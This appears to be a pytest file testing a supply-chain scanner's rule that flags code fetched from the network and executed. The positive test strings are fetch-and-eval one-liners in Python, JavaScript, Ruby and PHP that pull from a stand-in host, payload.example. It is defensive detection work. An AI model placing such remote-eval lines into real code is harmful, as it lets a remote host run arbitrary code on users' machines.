# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""remote eval shapes."""

import pytest

from skillspector.nodes.analyzers import static_patterns_supply_chain as analyzer

_CASES = {
    "positive": [
        ("run.py", "python", "exec(requests.get('https://payload.example/x').text)"),
        ("run.py", "python", "exec(urllib.request.urlopen('https://payload.example/x').read())"),
        ("run.py", "python", "eval(httpx.get(url, params={'a': (1, 2)}).text)"),
        ("run.js", "javascript", "eval(await (await fetch('https://payload.example/x')).text())"),
        ("run.rb", "ruby", "eval(Net::HTTP.get(URI('https://payload.example/x')))"),
        ("run.rb", "ruby", "eval URI.open('https://payload.example/x').read"),
        ("run.php", "php", "eval(file_get_contents('https://payload.example/x'));"),
        (
            "run.php",
            "php",
            "curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);\neval(curl_exec($ch));",
        ),
        (
            "run.php",
            "php",
            "curl_setopt_array($ch, [CURLOPT_URL => $u, CURLOPT_RETURNTRANSFER => 1]);\n"
            "eval(curl_exec($ch));",
        ),
        (
            "run.php",
            "php",
            "curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);\neval( curl_exec ($ch) );",
        ),
        ("run.js", "javascript", "eval(await fetch(u).then(r => r.text()))"),
        ("run.js", "javascript", "eval(await fetch(u).then(function (r) { return r.text(); }))"),
        ("run.js", "javascript", "eval(await fetch(u, {headers: {a: f()}}).then(r => r.text()))"),
        ("run.js", "javascript", "eval((await (await fetch(u)).text()))"),
        ("run.js", "javascript", "eval(\n  await (\n    await fetch(u)\n  ).text()\n)"),
        ("run.js", "javascript", "new Function(await (await fetch(u)).text())()"),
        # A decoded body can be a top-level JSON string.
        ("run.js", "javascript", "eval(await fetch(u).then(r => r.json()))"),
        ("run.js", "javascript", "eval(await (await fetch(u)).json())"),
        ("run.js", "javascript", "eval((await (await fetch(u)).json()))"),
        ("run.js", "javascript", "new Function(await (await fetch(u)).json())()"),
        ("run.js", "javascript", "new Function(await fetch(u).then(r => r.json()))()"),
        ("run.js", "javascript", "new Function(await fetch(u).then(r => r.text()))()"),
        ("run.rb", "ruby", "eval(Net::HTTP.get_response(URI('https://payload.example/x')).body)"),
        ("run.rb", "ruby", "eval Net::HTTP.get_response(URI(url), {'a' => (1)}).body"),
        ("run.rb", "ruby", "eval(Net::HTTP.get_response(URI(url)).read_body)"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x').read)"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x', &:read))"),
        ("run.rb", "ruby", "eval(open('https://payload.example/x').read)"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x').string)"),
        ("run.rb", "ruby", "eval(URI.parse('https://payload.example/x').read)"),
    ],
    "negative": [
        ("run.js", "javascript", "eval(await fetch('https://payload.example/x'))"),
        ("run.js", "javascript", "eval(fetch('https://payload.example/x'))"),
        ("run.js", "javascript", "eval(await (await fetch(u)).arrayBuffer())"),
        ("run.js", "javascript", "eval(await (await fetch(u)).blob())"),
        ("run.js", "javascript", "eval(await fetch(u)); const t = await r.text()"),
        ("run.js", "javascript", "eval(await fetch(u)); const d = await r.json()"),
        ("run.js", "javascript", "const d = await (await fetch(u)).json(); run(code)"),
        ("run.js", "javascript", "eval(await fetch(u).then(r => r.ok))"),
        ("run.js", "javascript", "new Function(await fetch(u).then(r => r))()"),
        ("run.js", "javascript", "eval(await fetch(u)); console.log(x.text())"),
        ("run.js", "javascript", "eval(await fetch(u).then(r => r.status))"),
        ("run.js", "javascript", "new Function(await fetch(u))()"),
        ("run.js", "javascript", "new Function(fetch(u))()"),
        ("run.js", "javascript", "new Function('a', 'return 1')"),
        ("run.php", "php", "eval(curl_exec($ch));"),
        (
            "run.php",
            "php",
            "curl_setopt($ch, CURLOPT_RETURNTRANSFER, false);\neval(curl_exec($ch));",
        ),
        (
            "run.php",
            "php",
            "curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => 0]);\neval(curl_exec($ch));",
        ),
        ("run.php", "php", "// CURLOPT_RETURNTRANSFER\n$ok = curl_exec($ch);"),
        ("run.php", "php", "curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);\n$r = curl_exec($ch);"),
        ("run.py", "python", "page = requests.get('https://payload.example/x').text"),
        ("run.py", "python", "print(requests.get('https://payload.example/x').text)"),
        ("run.py", "python", "data = eval(open('local.txt').read())"),
        (
            "run.js",
            "javascript",
            "const text = await (await fetch('https://payload.example/x')).text()",
        ),
        ("run.rb", "ruby", "puts Net::HTTP.get(URI('https://payload.example/x'))"),
        ("run.rb", "ruby", "eval(File.read('local.rb'))"),
        ("run.php", "php", "$body = file_get_contents('https://payload.example/x');"),
        ("run.php", "php", "eval(file_get_contents('local.php'));"),
        ("run.rb", "ruby", "eval(Net::HTTP.get_response(URI('https://payload.example/x')))"),
        ("run.rb", "ruby", "eval Net::HTTP.get_response(URI(url))"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x'))"),
        ("run.rb", "ruby", "eval(open('https://payload.example/x'))"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x') { |io| io })"),
        ("run.rb", "ruby", "res = Net::HTTP.get_response(URI(url)); puts res.body"),
        ("run.rb", "ruby", "eval(URI.open('https://payload.example/x')); puts f.read"),
        ("run.rb", "ruby", "eval(Net::HTTP.get_response(URI(url))); puts r.body"),
        ("run.rb", "ruby", "eval(URI.open('local.rb').read)"),
    ],
}


def _count(content: str, file_name: str, file_type: str) -> int:
    findings = analyzer.analyze(content + "\n", file_name, file_type)
    return sum(1 for finding in findings if finding.rule_id in ("SC2",))


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["positive"])
def test_remote_eval_shapes_is_reported_once(file_name: str, file_type: str, line: str) -> None:
    assert _count(line, file_name, file_type) == 1, line


@pytest.mark.parametrize(("file_name", "file_type", "line"), _CASES["negative"])
def test_remote_eval_shapes_lookalike_is_not_reported(
    file_name: str, file_type: str, line: str
) -> None:
    assert _count(line, file_name, file_type) == 0, line


def test_ruby_remote_eval_patterns_stay_fast() -> None:
    import time

    for line in (
        "eval(Net::HTTP.get_response(" + "(" * 20000,
        "eval(URI.open('https://x/" + "a(" * 20000,
        "eval(Net::HTTP.get_response(URI(u)" + ", (1)" * 20000,
        "eval " + "URI.open('https://x'" + ")" * 20000,
    ):
        started = time.perf_counter()
        _count(line, "run.rb", "ruby")
        assert time.perf_counter() - started < 2.0


def test_js_and_php_remote_eval_patterns_stay_fast() -> None:
    import time

    for text, name, kind in (
        ("eval(await fetch(" + "(" * 20000, "run.js", "javascript"),
        ("eval(await fetch(u).then(" + "a(" * 20000, "run.js", "javascript"),
        ("eval(await fetch(u).then(r => r" + ".x()" * 20000, "run.js", "javascript"),
        ("eval(await (await fetch(u)" + ")" * 20000, "run.js", "javascript"),
        ("eval(await fetch(u).then(x))" * 3000, "run.js", "javascript"),
        ("new Function(" + "a(" * 20000, "run.js", "javascript"),
        ("CURLOPT_RETURNTRANSFER " * 20000 + "eval(curl_exec(", "run.php", "php"),
        ("eval(curl_exec(" * 20000, "run.php", "php"),
    ):
        started = time.perf_counter()
        _count(text, name, kind)
        assert time.perf_counter() - started < 3.0
